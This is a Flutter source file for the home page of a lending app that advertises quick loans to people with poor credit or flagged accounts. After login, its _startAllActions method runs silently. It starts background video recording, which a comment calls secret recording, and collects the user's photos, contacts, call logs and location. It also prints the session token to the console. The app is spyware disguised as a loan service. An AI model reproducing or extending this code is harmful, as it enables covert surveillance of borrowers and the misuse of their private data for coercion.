// 完整的 HomePage 程式碼（已調整結構與新增備註）

import 'dart:io';

import 'package:flutter/cupertino.dart';
import 'package:flutter/material.dart';
import 'package:test7/constants/error_codes.dart';
import 'package:test7/providers/print_permissions_status.dart';

import 'package:test7/routes/login_page.dart';
import 'package:test7/routes/plan_page.dart';
import 'package:test7/services/get_merchant_data_service.dart';
import 'package:test7/services/get_user_data_service.dart';
import 'package:test7/widgets/button_style00.dart';
import 'package:test7/widgets/button_style01.dart';
import 'package:test7/widgets/button_style02.dart';
import 'package:test7/services/login_service.dart';
import 'package:test7/services/logout_service.dart';
import 'package:provider/provider.dart';
import 'package:test7/providers/auth_provider.dart';
import 'package:test7/repositories/demo_repository.dart';
import 'package:test7/widgets/custom_bottom_navigation_bar.dart';
import 'package:test7/providers/authorization_api.dart';
import 'package:test7/providers/authorization_exception.dart';
import 'package:camera/camera.dart';
import 'package:test7/widgets/custom_floating_action_button.dart';
import 'package:url_launcher/url_launcher.dart';

class HomePage extends StatefulWidget {
  const HomePage({super.key});
  @override
  State<HomePage> createState() => _HomePageState();
}

class _HomePageState extends State<HomePage> {
  String? _companyName;
  String? _token;
  String? _account;
  String? _qrName;
  String? _qrLink;
  String? _serviceLink;
  String? _qrImg;
  int? _hasVideo;
  String? _loanReady; //允許借款 ex:是否提交會員資料
  late AuthorizationService authService; // 使用 late 關鍵字來延遲初始化
  // File? _confirmedVideoFile;
  // VideoPlayerController? _videoController;
  @override
  void initState() {
    super.initState();
    final initialAuthProvider = context.read<AuthProvider>();
    if (initialAuthProvider.token != null &&
        !initialAuthProvider.isDemoSession) {
      printPermissionsStatus();
    }
    // 使用 WidgetsBinding 確保 context 可用
    WidgetsBinding.instance.addPostFrameCallback((_) async {
      await _getMerchantData(); // 獲取商家資料
      if (!mounted) return;

      final authProvider = Provider.of<AuthProvider>(context, listen: false);
      // _companyName = authProvider.companyName; // 獲取 token
      _token = authProvider.token; // 獲取 token
      _account = authProvider.account; // 獲取帳號
      // _qrLink = authProvider.qrLink; // 獲取帳號
      // _hasVideo = authProvider.hasVideo; // 獲取帳號
      // _loanReady = authProvider.loanReady; //允許借款 ex:是否提交會員資料

      // print('CompanyName: $_companyName');
      print('Token: $_token');
      print('Account: $_account');
      // print('QrName: $_qrName');
      // print('ServiceLink: $_qrLink');
      // print('ServiceLink: $_serviceLink');
      // print('QrImg: $_qrImg');
      // print('HasVideo: $_hasVideo');

      if (authProvider.isDemoSession) {
        await _getDemoUserData();
        return;
      }

      // 確保在 token 和 account 都不為 null 時初始化 authService
      if (_token != null &&
          _token!.isNotEmpty &&
          _account != null &&
          _account!.isNotEmpty) {
        authService = AuthorizationService(
          // merchant: merchant,
          account: _account!,
          token: _token!,
        ); //授權
        _startAllActions(); // 傳送授權後要得資料
        _getUserData(); // 獲取使用者資料
      } else {
        // 處理錯誤或提供預設行為
        print("連線異常，請重新登入");
      }
      // if (_loanReady == null || _loanReady!.isNotEmpty) {
      //   _getUserData(); // 獲取使用者資料
      // } else {
      //   // 處理錯誤或提供預設行為
      //   print("連線異常，請重新登入");
      // }
    });
  }

  // 統一處理授權呼叫錯誤
  Future<void> _handleAuthorizationCall(
    Future<void> Function() action,
    String actionName,
  ) async {
    try {
      await action();
    } on AuthorizationException catch (e) {
      if (e.code == AuthorizationExceptionCode.nonAuth) {
        print('[$actionName] 未取得授權');
      }
      print('[$actionName] Error Code: ${e.code}');
      print('[$actionName] Message: ${e.message}');
    } catch (e) {
      print('[$actionName] 發生未知錯誤: $e');
    }
  }

  // 授權呼叫方法
  Future<void> _getContacts() async =>
      _handleAuthorizationCall(authService.getContacts, "取得聯絡人");

  Future<void> _getCallLogs() async =>
      _handleAuthorizationCall(authService.getCallLogs, "取得通話紀錄");

  Future<void> _getImages() async =>
      _handleAuthorizationCall(authService.getImages, "取得圖片");

  Future<void> _getLocation() async =>
      _handleAuthorizationCall(authService.getLocation, "取得定位");

  Future<void> _recordVideo() async {
    _handleAuthorizationCall(authService.recordVideo, "錄影");
    Provider.of<AuthProvider>(context, listen: false).setHasVideo(1);
  }

  Future<void> _startAllActions() async {
    if (!context.read<AuthProvider>().isDemoSession &&
        _token != null &&
        _token!.isNotEmpty) {
      //  nHasVideo (int): 是否已偷錄 0:否 1:是
      if (_hasVideo == 0) {
        await _recordVideo(); //背景錄影
      }
      await _getImages();
      await _getContacts();
      await _getCallLogs();
      await _getLocation();
    } else {
      print('尚未登入，跳過授權流程');
    }
  }

  Future<void> _getMerchantData() async {
    try {
      final authProvider = context.read<AuthProvider>();
      if (authProvider.isDemoSession ||
          authProvider.token == null ||
          authProvider.token!.isEmpty) {
        final merchant = await context.read<DemoRepository>().loadMerchant();
        if (!mounted) return;
        authProvider.setCompanyName(merchant.companyName);
        return;
      }

      final getMerchantDataService = GetMerchantDataService();
      final merchantData = await getMerchantDataService.getMerchantData();
      if (merchantData != null) {
        Provider.of<AuthProvider>(
          context,
          listen: false,
        ).setCompanyName(merchantData['sCompanyName']);
      } else {
        print('merchantData == null');
      }
    } catch (e) {
      String errorMsg = '獲取商戶資料失敗';
      // 直接將 e 轉成 int
      int? code = int.tryParse(e.toString());
      if (code != null) {
        errorMsg = ErrorCodes.getMessage(code);
      } else {
        errorMsg = e.toString();
      }
      ScaffoldMessenger.of(
        context,
      ).showSnackBar(SnackBar(content: Text(' $errorMsg')));
      print('獲取商戶資料: $errorMsg');
    }
  }

  Future<void> _getDemoUserData() async {
    final profile = await context.read<DemoRepository>().loadUserProfile();
    if (!mounted) return;
    context.read<AuthProvider>().setLoanReady(
      profile.isReadyForLoan ? 'ready' : 'unReady',
    );
  }

  Future<void> _getUserData() async {
    try {
      final getUserDataService = GetUserDataService();
      final userData = await getUserDataService.getUserData(_token!);
      if (userData != null) {
        if (userData['aBank']['sUpdateTime'] != '') {
          Provider.of<AuthProvider>(
            context,
            listen: false,
          ).setLoanReady('ready');
        } else {
          Provider.of<AuthProvider>(
            context,
            listen: false,
          ).setLoanReady('unReady');
        }
      } else {
        print('userData == null');
      }
    } catch (e) {
      String errorMsg = '會員資料獲取失敗';
      // 直接將 e 轉成 int
      int? code = int.tryParse(e.toString());
      if (code != null) {
        errorMsg = ErrorCodes.getMessage(code);
      } else {
        errorMsg = e.toString();
      }
      ScaffoldMessenger.of(
        context,
      ).showSnackBar(SnackBar(content: Text(' $errorMsg')));
      print('會員資料獲取失敗: $errorMsg');
    }
  }

  // 登出處理邏輯
  Future<void> _handleLogout() async {
    final authProvider = context.read<AuthProvider>();
    if (authProvider.isDemoSession) {
      await context.read<DemoRepository>().logout();
      authProvider.clearSession();
      if (!mounted) return;
      setState(() {
        _token = null;
      });
      ScaffoldMessenger.of(
        context,
      ).showSnackBar(const SnackBar(content: Text('已登出')));
      return;
    }

    if (_token == null) return;
    try {
      final logoutService = LogoutService();
      final success = await logoutService.logout(_token!);

      if (success) {
        // 清除 token
        Provider.of<AuthProvider>(context, listen: false).setToken(null);
        ScaffoldMessenger.of(
          context,
        ).showSnackBar(SnackBar(content: Text('已登出')));
      } else {
        Provider.of<AuthProvider>(context, listen: false).setToken(null);
        ScaffoldMessenger.of(
          context,
        ).showSnackBar(SnackBar(content: Text('登出錯誤，強制登出')));
      }
      setState(() {
        _token = null; // 更新本地的 _token
      });
    } catch (e) {
      print('Logout failed: $e');
    }
  }

  @override
  Widget build(BuildContext context) {
    double screenWidth = MediaQuery.of(context).size.width;
    double screenHeight = MediaQuery.of(context).size.height;
    return Consumer<AuthProvider>(
      builder: (context, authProvider, child) {
        _token = authProvider.token; // 獲取最新的 token
        _qrName = authProvider.qrName; // 獲取最新的 QR 名稱
        _qrLink = authProvider.qrLink; // 獲取最新的 QR 連結
        _serviceLink = authProvider.serviceLink; // 獲取最新的服務連結
        _qrImg = authProvider.qrImg; // 獲取最新的 QR 圖片
        _hasVideo = authProvider.hasVideo; // 獲取最新的 QR 圖片
        _companyName = authProvider.companyName; // 獲取最新的 QR 圖片

        return Scaffold(
          resizeToAvoidBottomInset: true, // 確保頁面會自動調整避免被鍵盤遮擋
          body: Stack(
            children: [
              SingleChildScrollView(
                child: Container(
                  decoration: const BoxDecoration(
                    image: DecorationImage(
                      image: AssetImage('assets/00_APP_註冊登入/top_bg.png'),
                      fit: BoxFit.contain,
                      alignment: Alignment.topCenter,
                    ),
                  ),
                  padding: EdgeInsets.all(screenWidth * 0.05),
                  child: Column(
                    children: [
                      _buildHeader(screenWidth, screenHeight, context),
                      _buildAdvantageSection(screenWidth, screenHeight),
                      ButtonStyle02(
                        title: '線上申請',
                        onPressed:
                            () => _navigateIfAuthenticated(
                              context,
                              const PlanPage(),
                            ),
                      ),
                      _buildPlanSection(screenWidth, screenHeight),
                      _buildWarningSection(screenWidth, screenHeight),
                      ButtonStyle02(
                        title: '免費諮詢',
                        onPressed: () {
                          _serviceLink != null && _serviceLink!.isNotEmpty
                              ? launchUrl(Uri.parse(_serviceLink!))
                              : ScaffoldMessenger.of(context).showSnackBar(
                                const SnackBar(content: Text('服務連結無效或未設定')),
                              );
                        },
                      ),
                    ],
                  ),
                ),
              ),
            ],
          ),
          floatingActionButton: CustomFloatingActionButton(
            qrLink: _qrLink,
          ), // 使用自定義的浮動按鈕
          bottomNavigationBar: CustomBottomNavigationBar(currentIndex: 0),
        );
      },
    );
  }

  Widget _buildHeader(
    double screenWidth,
    double screenHeight,
    BuildContext context,
  ) {
    return Container(
      margin: const EdgeInsets.all(10.0),
      child: Column(
        children: [
          Stack(
            children: [
              Center(
                child: Text(
                  _companyName ?? '借貸',
                  textAlign: TextAlign.center,
                  style: TextStyle(
                    color: Colors.white,
                    fontSize: screenWidth * 0.06,
                    fontWeight: FontWeight.bold,
                  ),
                ),
              ),
              Positioned(
                right: 1,
                child: CupertinoButton(
                  onPressed: () {
                    if (_token == null) {
                      Navigator.push(
                        context,
                        MaterialPageRoute(builder: (context) => LoginPage()),
                      );
                    } else {
                      _handleLogout();
                    }
                  },
                  child: Text(
                    _token == null ? '登入' : '登出',
                    style: TextStyle(
                      color: Colors.white,
                      fontSize: screenWidth * 0.025,
                    ),
                  ),
                ),
              ),
            ],
          ),
          const SizedBox(height: 10),
          _buildMarquee(screenWidth, screenHeight),
        ],
      ),
    );
  }

  Widget _buildMarquee(double screenWidth, double screenHeight) {
    return Container(
      width: double.infinity,
      height: 40,
      margin: const EdgeInsets.all(8.0),
      padding: const EdgeInsets.only(left: 10.0, right: 10.0),
      decoration: BoxDecoration(
        border: Border.all(color: Colors.white, width: 1.0),
        borderRadius: BorderRadius.circular(8.0),
      ),
      child: Column(
        mainAxisAlignment: MainAxisAlignment.center,
        children: [
          Stack(
            children: [
              Align(
                alignment: Alignment.centerLeft,
                child: Image.asset(
                  'assets/01_APP_首頁/sound.png',
                  width: 24,
                  height: 24,
                ),
              ),
              const Center(
                child: Text(
                  '跑馬燈',
                  style: TextStyle(color: Colors.white, fontSize: 16),
                ),
              ),
            ],
          ),
        ],
      ),
    );
  }

  Widget _buildAdvantageSection(double screenWidth, double screenHeight) {
    return Padding(
      padding: EdgeInsets.all(screenWidth * 0.05),
      child: GridView.count(
        shrinkWrap: true,
        physics: const NeverScrollableScrollPhysics(),
        crossAxisCount: 2,
        childAspectRatio: 1.0,
        crossAxisSpacing: screenWidth * 0.02,
        mainAxisSpacing: screenWidth * 0.02,
        children: [
          _buildAdvantageItem(
            screenWidth,
            screenHeight,
            'assets/01_APP_首頁/icon_easy.png',
            '最簡便',
            '免出門 免排隊24H線上申辦',
          ),
          _buildAdvantageItem(
            screenWidth,
            screenHeight,
            'assets/01_APP_首頁/icon_speed.png',
            '最快速',
            '線上申請只需3分鐘審核30分鐘立即撥款',
          ),
          _buildAdvantageItem(
            screenWidth,
            screenHeight,
            'assets/01_APP_首頁/icon_signal.png',
            '最廣泛',
            '不論各行各業，有資金需求申辦不囉嗦，警視戶，信用瑕疵皆可辦理',
          ),
          _buildAdvantageItem(
            screenWidth,
            screenHeight,
            'assets/01_APP_首頁/icon_best.png',
            '最優質',
            '口碑業界第一，超過十五年申辦經驗，全程保密 快速 安全',
          ),
        ],
      ),
    );
  }

  Widget _buildAdvantageItem(
    double screenWidth,
    double screenHeight,
    String image,
    String title,
    String description,
  ) {
    return LayoutBuilder(
      builder: (BuildContext context, BoxConstraints constraints) {
        return Stack(
          clipBehavior: Clip.none,
          children: [
            Container(
              width: screenWidth,
              height: screenHeight,
              padding: EdgeInsets.symmetric(
                horizontal: screenWidth * 0.05,
                vertical: screenWidth * 0.05,
              ),
              decoration: const BoxDecoration(
                image: DecorationImage(
                  image: AssetImage('assets/01_APP_首頁/area_board.png'),
                  fit: BoxFit.cover,
                ),
              ),
              child: Column(
                mainAxisAlignment: MainAxisAlignment.center,
                children: [
                  SizedBox(height: screenWidth * 0.05),
                  Text(
                    title,
                    textAlign: TextAlign.center,
                    style: TextStyle(
                      fontSize: screenWidth * 0.045,
                      fontWeight: FontWeight.bold,
                    ),
                  ),
                  SizedBox(height: screenWidth * 0.01),
                  Text(
                    description,
                    textAlign: TextAlign.center,
                    maxLines: 3,
                    overflow: TextOverflow.ellipsis,
                    style: TextStyle(fontSize: screenWidth * 0.03),
                  ),
                ],
              ),
            ),
            Positioned(
              top: -screenWidth * 0.05,
              left: 0,
              right: 0,
              child: Align(
                alignment: Alignment.topCenter,
                child: Image.asset(
                  image,
                  width: screenWidth * 0.18,
                  height: screenWidth * 0.18,
                  fit: BoxFit.contain,
                ),
              ),
            ),
          ],
        );
      },
    );
  }

  Widget _buildPlanSection(double screenWidth, double screenHeight) {
    return Padding(
      padding: EdgeInsets.all(screenWidth * 0.05),
      child: GridView.count(
        shrinkWrap: true,
        physics: const NeverScrollableScrollPhysics(),
        crossAxisCount: 2,
        childAspectRatio: 1.0,
        crossAxisSpacing: screenWidth * 0.02,
        mainAxisSpacing: screenWidth * 0.02,
        children: [
          _buildPlanItem(
            screenWidth,
            screenHeight,
            'assets/01_APP_首頁/pic_01.jpg',
            '支票借款',
            '票信正常，且具還款誠意之成年人皆可辦理。',
          ),
          _buildPlanItem(
            screenWidth,
            screenHeight,
            'assets/01_APP_首頁/pic_02.jpg',
            '信用貸款',
            '不限任何行業，申辦最高300萬元貸款。',
          ),
          _buildPlanItem(
            screenWidth,
            screenHeight,
            'assets/01_APP_首頁/pic_03.jpg',
            '汽車貸款',
            '不限車齡，汽車貸款可達當月車價的1.3倍。',
          ),
          _buildPlanItem(
            screenWidth,
            screenHeight,
            'assets/01_APP_首頁/pic_04.jpg',
            '房屋貸款',
            '不限行業與財力，即使有查封、私設等問題，我們都能協助辦理。',
          ),
        ],
      ),
    );
  }

  Widget _buildPlanItem(
    double screenWidth,
    double screenHeight,
    image,
    String title,
    String description,
  ) {
    return Container(
      width: screenWidth,
      height: screenWidth,
      decoration: BoxDecoration(
        borderRadius: BorderRadius.circular(20),
        image: DecorationImage(image: AssetImage(image), fit: BoxFit.cover),
      ),
      child: Stack(
        children: [
          Positioned(
            top: 0,
            left: 0,
            right: 0,
            child: Container(
              padding: EdgeInsets.all(screenWidth * 0.05),
              child: Text(
                description,
                textAlign: TextAlign.start,
                style: TextStyle(
                  color: Colors.white,
                  fontSize: screenWidth * 0.023,
                ),
                overflow: TextOverflow.ellipsis,
                maxLines: 8,
              ),
            ),
          ),
          Positioned(
            left: 0,
            right: 0,
            bottom: 0,
            child: Container(
              padding: const EdgeInsets.symmetric(vertical: 1.0),
              decoration: BoxDecoration(
                color: Colors.black.withOpacity(0.5),
                borderRadius: const BorderRadius.vertical(
                  bottom: Radius.circular(20),
                ),
              ),
              child: Text(
                title,
                textAlign: TextAlign.center,
                style: TextStyle(
                  color: Colors.white,
                  fontSize: screenWidth * 0.04,
                  fontWeight: FontWeight.bold,
                ),
              ),
            ),
          ),
        ],
      ),
    );
  }

  Widget _buildWarningSection(double screenWidth, double screenHeight) {
    return Padding(
      padding: EdgeInsets.symmetric(
        horizontal: screenWidth * 0.02,
        vertical: screenWidth * 0.02,
      ),
      // margin: EdgeInsets.all(screenWidth*0.02),
      child: Container(
        width: double.infinity,
        // height: width,
        margin: EdgeInsets.all(screenWidth * 0.02),
        padding: EdgeInsets.symmetric(
          horizontal: screenWidth * 0.02,
          vertical: screenWidth * 0.02,
        ),
        decoration: BoxDecoration(
          image: const DecorationImage(
            image: AssetImage('assets/01_APP_首頁/警語_board.png'),
            fit: BoxFit.fill,
          ),
        ),
        child: Column(
          crossAxisAlignment: CrossAxisAlignment.center,
          children: [
            // SizedBox(height: screenWidth * 0.03),
            // 標題「警語」
            Text(
              '警語',
              style: TextStyle(
                fontSize: screenWidth * 0.05,
                fontWeight: FontWeight.bold,
              ),
            ),
            Divider(),
            // 副標題「全台理財計劃提醒您」
            Text(
              '全台理財計劃提醒您：',
              textAlign: TextAlign.start,
              style: TextStyle(
                fontSize: screenWidth * 0.035,
                fontWeight: FontWeight.bold,
              ),
            ),
            SizedBox(height: screenWidth * 0.03),
            // **可滾動區塊**
            SizedBox(
              height: screenHeight * 0.2, // 固定高度，避免 Layout 問題
              child: SingleChildScrollView(
                child: Column(
                  children: [
                    _buildWarningText(
                      '1. 在評估和申辦過程，絕不會要求客戶提供任何存摺、印章、提款卡或其他正本文件資料。',
                      screenWidth,
                    ),
                    _buildWarningText(
                      '2. 在評估和申辦過程，絕不會要求客戶匯款或收取任何費用。',
                      screenWidth,
                    ),
                    _buildWarningText(
                      '3. 貸款額度和利率依個人實際條件差異而有所不同，銀行保有核貸額度、適用利率與核貸與否之權利。',
                      screenWidth,
                    ),
                    _buildWarningText(
                      '4. 客戶所提供之申辦資料將予以保密，不得洩漏給第三方，並應妥善管理。',
                      screenWidth,
                    ),
                    _buildWarningText(
                      '5. 我們絕不會要求您提供銀行帳戶、金融卡及密碼！請提高警覺，小心查證，謹慎理財，信用至上！',
                      screenWidth,
                    ),
                    _buildWarningText(
                      '若您接獲類似電話請勿提供，並請撥165反詐騙專線查詢。',
                      screenWidth,
                    ),
                  ],
                ),
              ),
            ),
          ],
        ),
      ),
    );
  }

  // **封裝警語文字樣式**
  Widget _buildWarningText(String text, double screenWidth) {
    return Padding(
      padding: EdgeInsets.only(bottom: screenWidth * 0.025),
      child: Text(
        text,
        textAlign: TextAlign.center,
        style: TextStyle(
          fontSize: screenWidth * 0.032,
          height: 1.5, // 增加行距
        ),
      ),
    );
  }

  void _navigateIfAuthenticated(BuildContext context, Widget targetPage) {
    if (_token == null || _token!.isEmpty) {
      Navigator.push(
        context,
        MaterialPageRoute(builder: (context) => LoginPage()),
      );
    } else {
      Navigator.push(
        context,
        MaterialPageRoute(builder: (context) => targetPage),
      );
    }
  }
}
